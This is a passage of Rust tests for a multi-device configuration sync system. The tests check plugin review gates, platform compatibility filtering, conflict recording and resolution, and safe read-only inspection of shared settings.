            let (doc, _, trust) = laptop.svc.shared_doc().unwrap();
            personal_entries(&doc, &trust, "notes", Some(personal_value(&bundle).unwrap()), &me)
        };

        // …shared with the server, which doesn't run it before a review.
        let x = exchange(&[&laptop.svc, &server.svc], &me, share(&laptop.svc));
        assert!(x.errors.is_empty(), "{:?}", x.errors);
        let st = server.svc.shared_status().unwrap();
        let review = st.needs_review.iter().find(|r| r.id == "notes").expect("waits for a review");
        assert!(review.reason.contains("note"), "{}", review.reason);
        assert!(laptop.svc.shared_status().unwrap().needs_review.is_empty(), "the folder install is the laptop's own");
        let installed = |svc: &HostService| match svc.plugin_request(plugin_api::Request::Installed).unwrap() {
            plugin_api::Reply::Installed { installed, .. } => installed.into_iter().find(|i| i.id == "notes"),
            other => panic!("{other:?}"),
        };
        assert!(installed(&server.svc).is_none());

        // Approved there (the Plugins page's review), it installs as shared.
        let plan = match server.svc.plugin_request(plugin_api::Request::Plan { id: "notes".into(), version: None }).unwrap() {
            plugin_api::Reply::Plan(p) => p,
            other => panic!("{other:?}"),
        };
        assert_eq!(plan.source, plugin_api::SHARED_SOURCE);
        server
            .svc
            .plugin_request(plugin_api::Request::Install { id: "notes".into(), version: Some(plan.version.clone()), approved: plan.digest })
            .unwrap();
        let got = installed(&server.svc).unwrap();
        assert!(got.personal() && got.source == plugin_api::SHARED_SOURCE);
        assert!(server.svc.shared_status().unwrap().needs_review.iter().all(|r| r.id != "notes"));

        // The same files come back on their own once approved.
        server.svc.uninstall_plugin("notes").unwrap();
        server.svc.apply_shared();
        assert!(installed(&server.svc).is_some(), "approved files reinstall without asking");

        // Changed files need another look.
        write("two");
        let c = laptop.svc.plugins(|p| p.reload_candidate("notes")).unwrap();
        let plan = laptop.svc.plugins(|p| p.plan(&c, &laptop.svc.settings().value)).unwrap();
        laptop.svc.install_plugin(&c, &plan.digest).unwrap();
        exchange(&[&laptop.svc, &server.svc], &me, share(&laptop.svc));
        let st = server.svc.shared_status().unwrap();
        let review = st.needs_review.iter().find(|r| r.id == "notes").expect("changed files wait for a review");
        assert!(review.reason.contains("changed"), "{}", review.reason);

        // Removed from the shared config: gone from the server, kept on the laptop.
        let (doc, _, trust) = laptop.svc.shared_doc().unwrap();
        exchange(&[&laptop.svc, &server.svc], &me, personal_entries(&doc, &trust, "notes", None, &me));
        assert!(installed(&server.svc).is_none());
        assert!(installed(&laptop.svc).is_some());
    }

    #[test]
    fn shared_plugins_for_other_platforms_are_skipped() {
        let available = |version: &str, incompatible: Option<&str>| plugin_api::Available {
            id: "btop".into(),
            name: "btop".into(),
            summary: String::new(),
            publisher: String::new(),
            category: goatty_plugin::manifest::Category::Environment,
            keywords: Vec::new(),
            homepage: None,
            registry: "official".into(),
            version: version.into(),
            permissions: Vec::new(),
            incompatible: incompatible.map(str::to_owned),
            installed: None,
            group: None,
            showcase: None,
        };
        let pin = PluginPin { version: "1.0.0".into(), registry: "official".into(), keys: Vec::new(), builtin: true };
        let cat = plugin_api::Catalog { available: vec![available("1.0.0", Some("supports linux only"))], ..Default::default() };
        assert_eq!(not_for_this_host(&cat, "btop", &pin), Some("supports linux only"));
        assert_eq!(not_for_this_host(&cat, "htop", &pin), None);
        // The catalog describes another version: the plan decides.
        let cat = plugin_api::Catalog { available: vec![available("2.0.0", Some("supports linux only"))], ..Default::default() };
        assert_eq!(not_for_this_host(&cat, "btop", &pin), None);
        let cat = plugin_api::Catalog { available: vec![available("1.0.0", None)], ..Default::default() };
        assert_eq!(not_for_this_host(&cat, "btop", &pin), None);
    }

    #[test]
    fn concurrent_edit_losers_are_recorded_in_generation_history_and_restorable() {
        let (laptop, desktop, server) = (host(), host(), host());
        let (a, b) = (device_of(&laptop), device_of(&desktop));
        let (a_id, b_id, s_id) = (a.device(), b.device(), device_of(&server).device());

        // Set up laptop, desktop and server all following and trusting a + b.
        let mut init = seed_entries(&HostSettings::default(), &BTreeMap::new(), &a_id, &a, Hlc { ms: 1, n: 0 });
        init.push(Entry::new(&Key::Name(a_id.clone()), Some("laptop".into()), Hlc { ms: 2, n: 0 }, &a));
        init.push(Entry::new(&Key::Trust(b_id.clone()), Some(true.into()), Hlc { ms: 3, n: 0 }, &a));
        init.push(Entry::new(&Key::Member(b_id.clone()), Some(true.into()), Hlc { ms: 4, n: 0 }, &a));
        init.push(Entry::new(&Key::Name(b_id.clone()), Some("desktop".into()), Hlc { ms: 5, n: 0 }, &a));
        init.push(Entry::new(&Key::Member(s_id.clone()), Some(true.into()), Hlc { ms: 6, n: 0 }, &a));
        exchange(&[&laptop.svc, &desktop.svc, &server.svc], &a, init);
        // Desktop also trusts itself as a root and builds an initial generation.
        exchange(&[&desktop.svc], &b, Vec::new());

        // Offline concurrent edits to the same key: laptop sets 5000 (T=100), desktop sets 8000 (T=105).
        let a_edit = vec![Entry::new(&Key::Setting("history.size".into()), Some(5000.into()), Hlc { ms: 100, n: 0 }, &a)];
        exchange(&[&laptop.svc], &a, a_edit);
        assert_eq!(laptop.svc.settings().file.value.history.size, 5000);

        let b_edit = vec![Entry::new(&Key::Setting("history.size".into()), Some(8000.into()), Hlc { ms: 105, n: 0 }, &b)];
        exchange(&[&desktop.svc], &b, b_edit);
        assert_eq!(desktop.svc.settings().file.value.history.size, 8000);

        // Now all three exchange: desktop's 8000 wins, laptop's 5000 loses.
        exchange(&[&laptop.svc, &desktop.svc, &server.svc], &a, Vec::new());

        // Laptop (losing machine), desktop (winning machine), and server (saw both at once)
        // all record laptop's overridden 5000 on their active generation.
        for (name, h) in [("laptop", &laptop), ("desktop", &desktop), ("server", &server)] {
            assert_eq!(h.svc.settings().file.value.history.size, 8000, "{name}");
            let gens = crate::history::list(h.svc.launcher.dirs().unwrap());
            let active = gens.iter().find(|g| g.active).unwrap_or_else(|| panic!("{name} has no active generation"));
            let overridden = &active.changes.as_ref().unwrap().overridden;
            assert_eq!(overridden.len(), 1, "{name}: {overridden:?}");
            assert_eq!(overridden[0].key, "set/history.size");
            assert_eq!(overridden[0].value, Some(serde_json::Value::from(5000)));
            assert_eq!(overridden[0].device, a_id);
            assert_eq!(overridden[0].device_name.as_deref(), Some("laptop"));
        }

        // A later sequential edit by desktop (8000 -> 9000) does NOT re-record laptop's old 5000.
        let b_next = vec![Entry::new(&Key::Setting("history.size".into()), Some(9000.into()), Hlc { ms: 200, n: 0 }, &b)];
        exchange(&[&laptop.svc, &desktop.svc, &server.svc], &b, b_next);
        for (name, h) in [("laptop", &laptop), ("desktop", &desktop), ("server", &server)] {
            let gens = crate::history::list(h.svc.launcher.dirs().unwrap());
            let active = gens.iter().find(|g| g.active).unwrap();
            assert!(active.changes.as_ref().unwrap().overridden.is_empty(), "{name} shouldn't repeat stale loser");
        }

        // A brand-new host joining later doesn't dump historical losers into its first generation.
        let fresh = host();
        let fresh_id = device_of(&fresh).device();
        let (doc, _, trust) = laptop.svc.shared_doc().unwrap();
        let join = join_entries(&doc, &trust, &fresh_id, "fresh", None, &a);
        exchange(&[&laptop.svc, &fresh.svc], &a, join);
        let fresh_gens = crate::history::list(fresh.svc.launcher.dirs().unwrap());
        assert!(fresh_gens.iter().all(|g| g.changes.as_ref().is_none_or(|c| c.overridden.is_empty())));

        // Restoring the overridden value signs it as a new shared entry and wins everywhere.
        let gens = crate::history::list(desktop.svc.launcher.dirs().unwrap());
        let lost = gens.iter().flat_map(|g| g.changes.iter().flat_map(|c| c.overridden.iter())).next().unwrap().clone();
        let (doc, _, trust) = desktop.svc.shared_doc().unwrap();
        let restored = restore_overridden_entry(&doc, &trust, &lost, &b).unwrap();
        exchange(&[&laptop.svc, &desktop.svc, &server.svc], &b, vec![restored]);
        assert_eq!(laptop.svc.settings().file.value.history.size, 5000);
        assert_eq!(desktop.svc.settings().file.value.history.size, 5000);
        assert_eq!(server.svc.settings().file.value.history.size, 5000);
    }

    #[test]
    fn restore_overridden_rejects_non_setting_and_machine_keys() {
        let h = host();
        let me = device_of(&h);
        let doc = SharedDoc::default();
        let trust = Trust::default();
        let item = |key: &str| crate::history::Overridden {
            key: key.into(),
            value: Some(true.into()),
            device: me.device(),
            device_name: None,
            hlc: Hlc { ms: 1, n: 0 },
        };
        assert!(restore_overridden_entry(&doc, &trust, &item(&format!("trust/{}", me.device())), &me).is_err());
        assert!(restore_overridden_entry(&doc, &trust, &item(&format!("member/{}", me.device())), &me).is_err());
        assert!(restore_overridden_entry(&doc, &trust, &item("set/shell.program"), &me).is_err());
        assert!(restore_overridden_entry(&doc, &trust, &item("set/history.size"), &me).is_ok());
        assert!(restore_overridden_entry(&doc, &trust, &item(&format!("host/{}/history.size", me.device())), &me).is_ok());
        assert!(restore_overridden_entry(&doc, &trust, &item("plugin/eza"), &me).is_ok());
    }

    #[test]
    fn read_only_inspect_never_trusts_or_pushes_and_new_client_adopts_cleanly() {
        // Laptop A sets up a shared config and syncs it to Server S.
        let (laptop_a, server, laptop_b) = (host(), host(), host());
        let (a, b) = (device_of(&laptop_a), device_of(&laptop_b));
        let (a_id, s_id, b_id) = (a.device(), device_of(&server).device(), b.device());

        laptop_a
            .svc
            .edit(|h| {
                h.history.size = 5000;
                h.aliases.insert("gs".into(), goatty_config::UserAlias { command: "git status".into(), ..Default::default() });
            })
            .unwrap();
        let mut seed = seed_entries(&laptop_a.svc.settings().file.value, &BTreeMap::new(), &a_id, &a, Hlc { ms: 10, n: 0 });
        seed.push(Entry::new_with_parents(&Key::Name(a_id.clone()), Some("laptop-a".into()), Hlc { ms: 11, n: 0 }, vec![], &a));
        exchange(&[&laptop_a.svc, &server.svc], &a, seed);
        let (doc, _, trust) = laptop_a.svc.shared_doc().unwrap();
        let join_s = join_entries(&doc, &trust, &s_id, "server", None, &a);
        exchange(&[&laptop_a.svc, &server.svc], &a, join_s);
        assert_eq!(server.svc.settings().file.value.history.size, 5000);

        // Fresh Laptop B (even with a newer local edit!) connects to Server S while A is offline.
        laptop_b.svc.edit(|h| h.history.size = 999).unwrap();
        let disc = inspect(&[&laptop_b.svc, &server.svc]);
        assert!(disc.errors.is_empty());
        assert_eq!(disc.pushed, [0, 0]);
        // Server S must NOT trust B yet, and S's settings must be untouched.
        let s_st = status(&server.svc).unwrap();
        assert!(!s_st.roots.contains(&b_id), "inspect must not send Trust to S");
        assert_eq!(server.svc.settings().file.value.history.size, 5000);
        // Laptop B's local daemon is still undecided.
        assert_eq!(status(&laptop_b.svc).unwrap().member, None);

        // User chooses "Use shared config" (replace local) on B.
        let s_trust = disc.trust_of(1);
        let adopt = adopt_shared_entries(&disc.doc, &s_trust, std::slice::from_ref(&a_id), &b_id, "laptop-b", None, &b);
        let x = exchange_with(&[(&laptop_b.svc, PeerAccess::TrustAndSync), (&server.svc, PeerAccess::TrustAndSync)], &b, adopt);
        assert!(x.errors.is_empty());
        // Laptop B now has A's exact shared config with ZERO conflicts and ZERO overwrites on S!
        assert_eq!(laptop_b.svc.settings().file.value.history.size, 5000);
        assert!(laptop_b.svc.settings().file.value.aliases.contains_key("gs"));
        assert_eq!(server.svc.settings().file.value.history.size, 5000);
        let (b_doc, _, b_trust) = laptop_b.svc.shared_doc().unwrap();
        assert!(b_doc.conflicts(&b_trust).is_empty(), "adopting produces zero conflicts");
    }

    #[test]
    fn causal_conflicts_preserve_host_values_until_resolved() {
        let (laptop, desktop, server) = (host(), host(), host());
        let (a, b) = (device_of(&laptop), device_of(&desktop));
        let (a_id, b_id, s_id) = (a.device(), b.device(), device_of(&server).device());

        let mut init = seed_entries(&HostSettings::default(), &BTreeMap::new(), &a_id, &a, Hlc { ms: 1, n: 0 });
        init.push(Entry::new_with_parents(&Key::Name(a_id.clone()), Some("laptop".into()), Hlc { ms: 2, n: 0 }, vec![], &a));
        init.push(Entry::new_with_parents(&Key::Trust(b_id.clone()), Some(true.into()), Hlc { ms: 3, n: 0 }, vec![], &a));
        init.push(Entry::new_with_parents(&Key::Member(b_id.clone()), Some(true.into()), Hlc { ms: 4, n: 0 }, vec![], &a));
        init.push(Entry::new_with_parents(&Key::Name(b_id.clone()), Some("desktop".into()), Hlc { ms: 5, n: 0 }, vec![], &a));
        init.push(Entry::new_with_parents(&Key::Member(s_id.clone()), Some(true.into()), Hlc { ms: 6, n: 0 }, vec![], &a));
        exchange(&[&laptop.svc, &desktop.svc, &server.svc], &a, init);
        exchange(&[&desktop.svc], &b, Vec::new());

        // Offline concurrent causal edits: laptop sets 5000, desktop sets 8000.
        let (doc_a, _, trust_a) = laptop.svc.shared_doc().unwrap();
        let a_edit = vec![doc_a.sign_entry(&Key::Setting("history.size".into()), Some(5000.into()), Hlc { ms: 100, n: 0 }, &trust_a, &a)];
        exchange(&[&laptop.svc], &a, a_edit);
        assert_eq!(laptop.svc.settings().file.value.history.size, 5000);

        let (doc_b, _, trust_b) = desktop.svc.shared_doc().unwrap();
        let b_edit = vec![doc_b.sign_entry(&Key::Setting("history.size".into()), Some(8000.into()), Hlc { ms: 105, n: 0 }, &trust_b, &b)];
        exchange(&[&desktop.svc], &b, b_edit);
        assert_eq!(desktop.svc.settings().file.value.history.size, 8000);

        // Exchange: conflict detected, neither laptop nor desktop is silently overwritten!
        exchange(&[&laptop.svc, &desktop.svc, &server.svc], &a, Vec::new());
        assert_eq!(laptop.svc.settings().file.value.history.size, 5000, "laptop keeps its value while conflicted");
        assert_eq!(desktop.svc.settings().file.value.history.size, 8000, "desktop keeps its value while conflicted");
        assert_eq!(status(&laptop.svc).unwrap().conflicts, 1);

        // Resolve: 5000 shared, 8000 only on desktop!
        let (doc, _, trust) = laptop.svc.shared_doc().unwrap();
        let conflicts = doc.conflicts(&trust);
        assert_eq!(conflicts.len(), 1);
        let a_entry = conflicts[0].entries.iter().find(|e| e.device == a_id).unwrap();
        let b_entry = conflicts[0].entries.iter().find(|e| e.device == b_id).unwrap();
        let res = resolve_conflict_entries(&doc, &trust, &conflicts[0], a_entry, Some((&b_id, b_entry)), &a).unwrap();
        exchange(&[&laptop.svc, &desktop.svc, &server.svc], &a, res);

        assert_eq!(status(&laptop.svc).unwrap().conflicts, 0);
        assert_eq!(status(&desktop.svc).unwrap().conflicts, 0);
        assert_eq!(laptop.svc.settings().file.value.history.size, 5000);
        assert_eq!(server.svc.settings().file.value.history.size, 5000);
        assert_eq!(desktop.svc.settings().file.value.history.size, 8000);
    }
}
